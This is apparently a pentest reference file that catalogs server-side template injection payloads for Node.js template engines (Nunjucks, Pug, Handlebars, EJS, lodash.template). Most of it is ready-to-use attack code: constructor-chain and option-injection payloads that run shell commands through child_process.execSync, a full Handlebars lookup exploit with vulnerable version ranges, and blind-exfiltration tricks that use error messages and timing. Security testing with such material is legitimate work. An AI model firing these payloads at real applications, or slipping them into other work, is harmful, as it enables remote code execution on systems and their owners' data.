# SSTI — Node.js engines (EJS, Handlebars, Pug, Nunjucks, lodash.template)

Node SSTI has two shapes: **template-body** injection (Nunjucks/Pug/Handlebars expressions reach `process`) and **compiled-template option** injection (EJS/Handlebars/Pug/lodash splice attacker code into the generated function; mechanism, `x;…;s` wrapping, error-exfil and query-vs-body gotcha in `detection-oracle.md`). This file lists per-engine surfaces.

## Nunjucks (template-body)

**Mechanism** — sandboxed, but constructor chains from a built-in (`range`, `cycler`, `joiner`) reach
`global.process`.
```
{{7*7}}
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
```

## Pug (both shapes)

**Mechanism** — Pug compiles to JS; an in-template interpolation reaches `process`, and its compile
options are an option-injection surface.
```
#{ root.process.mainModule.require('child_process').execSync('id') }
- var x = global.process.mainModule.require('child_process').execSync('id')
```
The Pug compile-option gadget (and the same via **prototype pollution**, no injection needed) is in
`web-injection-prototype-pollution`.

## Handlebars (template-body)

**Signal:** `{{7*7}}` raises `Parse error on line 1` with `got 'INVALID'` and a stack naming `handlebars` (or the raw
text, where the app swallows the error); `{{this}}` → `[object Object]`.
**Where:** the chain below fits 4.x before 4.0.14, 4.1.0, 4.1.1, and 3.x before 3.0.7. On a later version send it once,
then test other `lookup` routes to `Function` (up to 4.5.2, or 3.0.7). From 4.6.0 test whether the app allows prototype
access: `{{#with "s"}}{{split}}{{/with}}` → `s`. Empty, or `constructor` still refused: go on to the app's own helpers
and objects (`detection-oracle.md`, "Application objects in the context").
**Test:** reach `Function` through `lookup` and run `id`:
```
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}
  {{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
  {{#with string.split as |codelist|}}
    {{this.pop}}{{this.push "return process.mainModule.require('child_process').execSync('id');"}}{{this.pop}}
    {{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}
  {{/with}}
{{/with}}{{/with}}{{/with}}
```
**Proof:** the `id` output in the rendered text.

## EJS / lodash.template / Handlebars (compiled-option)

**Mechanism** — these compile a template into a JS function assembled from options; injecting an option
splices attacker code into the generated function → RCE with **no template-body access**. Per-engine
option names:
```
# EJS — options often read from req.query (see detection-oracle.md for the full mechanism):
settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('touch /tmp/p');s
# lodash.template — the `variable`/`sourceURL` option splices into the compiled function:
{"variable":"x = this.process.mainModule.require('child_process').execSync('id')"}
# Handlebars — compile-time via a crafted options/partials object reaching Function constructor
```

**Blind oracle** — as in `detection-oracle.md`: wrap the payload to `throw new Error('OUT::'+out)` so
output surfaces in the 500, or `child_process.execSync('sleep 5')` for timing.
